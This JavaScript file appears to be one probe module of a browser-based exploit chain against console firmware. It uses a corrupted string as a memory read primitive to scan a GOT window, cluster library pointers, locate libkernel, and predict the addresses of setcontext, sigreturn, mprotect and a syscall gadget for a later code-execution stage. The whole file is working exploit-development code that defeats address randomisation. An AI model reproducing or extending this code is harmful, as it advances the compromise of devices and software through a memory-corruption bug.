// Probe v13: setcontext / libkernel scan over the already-read GOT window.
// Loaded after got-scan-v6.js. Called by k1-test-v9.js right after the v6
// fr_scan_got() while fr_corrupted still holds the 1 MiB GOT window
// (VT + GOT_WIN_BACK .. + GOT_WIN_LEN). No extra P45 redirect and no cycles.
//
// What it logs (all slots are GOT-relative with GOT_BASE_DELTA = 0x1d0000):
//   MEASURE-SC-LK   libkernel-like cluster (14.20 shape: n=31, span 0x478e0),
//                   first/lowest value, syscallCand = first + 7 (14.20/14.23
//                   elnino rule; not proven on 14.42), external entry count.
//   MEASURE-SC-NEAR-* external GOT entries in [first-0x30000, first+0x100000]
//                   outside the cluster: slot@value + delta from first.
//   MEASURE-SC-PRED 14.40-shape prediction with first = getpid
//                   (lkb = first - 0x1ba50): setcontext = lkb+0x1c9c0 =
//                   first+0xf70, sigreturn = lkb+0x1cfd0 = first+0x1580,
//                   mprotect = lkb+0x1cb80 = first+0x1130,
//                   errno = lkb+0xf890 = first-0xc1c0. Exact GOT matches
//                   are logged as slots, or "none".
//   MEASURE-SC-LOW-* low-12 (0x9c0, 0xfd0, 0x890, 0xa50, 0xc10, 0x760)
//                   matches in the same value range, up to 3 slots each.
// The 14.40 pointer values are hypotheses only: the 14.42 cluster low-12 set
// does not match the 14.40 libkernel low-12 set. A "none" result means the
// GOT has no such pointer; setcontext then must be computed from a libkernel
// base anchor.
const SC_NEAR_BACK = 0x30000;
const SC_NEAR_FWD = 0x100000;
const SC_LOW12 = [0x9c0, 0xfd0, 0x890, 0xa50, 0xc10, 0x760];
const SC_PRED = [
  ['setctx', 0xf70],
  ['sigret', 0x1580],
  ['mprot', 0x1130],
  ['errno', -0xc1c0],
];

function fr_setctx_scan(vt) {
  const src = fr_corrupted;
  const len = src ? Math.min(GOT_WIN_LEN, Number(src.length) || 0) : 0;
  const ext = [];
  for (let j = 0; src && j + 8 <= len; j += 8) {
    const v =
      (src.charCodeAt(j) & 255) |
      ((src.charCodeAt(j + 1) & 255) << 8) |
      ((src.charCodeAt(j + 2) & 255) << 16) |
      ((src.charCodeAt(j + 3) & 255) << 24);
    const hi =
      (src.charCodeAt(j + 4) & 255) |
      ((src.charCodeAt(j + 5) & 255) << 8) |
      ((src.charCodeAt(j + 6) & 255) << 16) |
      ((src.charCodeAt(j + 7) & 255) << 24);
    const value = (hi >>> 0) * 4294967296 + (v >>> 0);
    if (value === 0) continue;
    if (fr_is_module_like(value)) continue;
    if (!fr_is_lib_ptr(value)) continue;
    ext.push({ slot: GOT_WIN_BACK + j, value: value });
  }
  const gotSlot = (slot) => offhex(slot - GOT_BASE_DELTA);
  const sorted = ext.slice().sort((a, b) => a.value - b.value);
  const clusters = [];
  let cur = null;
  for (let i = 0; i < sorted.length; i++) {
    const e = sorted[i];
    if (!cur || e.value - cur.max > 0x40000) {
      cur = { entries: [], min: e.value, max: e.value };
      clusters.push(cur);
    }
    cur.entries.push(e);
    if (e.value > cur.max) cur.max = e.value;
  }
  let lk = null;
  let lkScore = Infinity;
  for (let i = 0; i < clusters.length; i++) {
    const c = clusters[i];
    const n = c.entries.length;
    const span = c.max - c.min;
    if (n < 10 || n > 70) continue;
    if (span < 0x40000 || span > 0x50000) continue;
    const score = Math.abs(span - 0x478e0) + Math.abs(n - 31) * 0x100;
    if (score < lkScore) {
      lkScore = score;
      lk = c;
    }
  }
  if (!lk) {
    fr_log('MEASURE-SC-LK', 'found=0|ext=' + ext.length + '|clusters=' + clusters.length + '|cycles=' + fr_stage);
    return;
  }
  const first = lk.entries[0].value;
  const last = lk.entries[lk.entries.length - 1].value;
  const firstSlot = lk.entries[0].slot - GOT_BASE_DELTA;
  const inLk = new Set();
  for (let i = 0; i < lk.entries.length; i++) inLk.add(lk.entries[i].slot + ':' + lk.entries[i].value);
  const near = sorted.filter(
    (e) => e.value >= first - SC_NEAR_BACK && e.value <= first + SC_NEAR_FWD && !inLk.has(e.slot + ':' + e.value),
  );
  fr_log(
    'MEASURE-SC-LK',
    'found=1|n=' + lk.entries.length +
      '|span=0x' + (last - first).toString(16) +
      '|first=' + hex64(first) +
      '|firstSlot=' + gotSlot(lk.entries[0].slot) +
      '|last=' + hex64(last) +
      '|near=' + near.length +
      '|syscallCand=' + hex64(first + 7) +
      '|ext=' + ext.length +
      '|cycles=' + fr_stage,
  );
  const nearLine = (e) => gotSlot(e.slot) + '@' + hex64(e.value) + '|d=' + offhex(e.value - first);
  for (let i = 0; i < near.length && i < 24; i += 4) {
    fr_log('MEASURE-SC-NEAR-' + (i / 4), near.slice(i, i + 4).map(nearLine).join(','));
  }
  const slotsOf = (target) => {
    const out = [];
    for (let i = 0; i < sorted.length && out.length < 8; i++) {
      if (sorted[i].value === target) out.push(gotSlot(sorted[i].slot));
    }
    return out.length ? out.join(',') : 'none';
  };
  const parts = ['anchor=getpid', 'first=' + hex64(first)];
  for (let i = 0; i < SC_PRED.length; i++) {
    const name = SC_PRED[i][0];
    const value = first + SC_PRED[i][1];
    parts.push(name + '=' + hex64(value));
    parts.push(name + 'Slot=' + slotsOf(value));
  }
  fr_log('MEASURE-SC-PRED', parts.join('|') + '|cycles=' + fr_stage);
  const nearAll = sorted.filter((e) => e.value >= first - SC_NEAR_BACK && e.value <= first + SC_NEAR_FWD);
  for (let half = 0; half < 2; half++) {
    const parts2 = [];
    for (let k = half * 3; k < half * 3 + 3; k++) {
      const lo = SC_LOW12[k];
      const hits = nearAll.filter((e) => (e.value & 0xfff) === lo);
      const text = hits.length
        ? hits.slice(0, 3).map((e) => gotSlot(e.slot) + '@' + hex64(e.value)).join(',')
        : 'none';
      parts2.push('0x' + lo.toString(16) + '=' + text);
    }
    fr_log('MEASURE-SC-LOW-' + half, parts2.join('|'));
  }
}
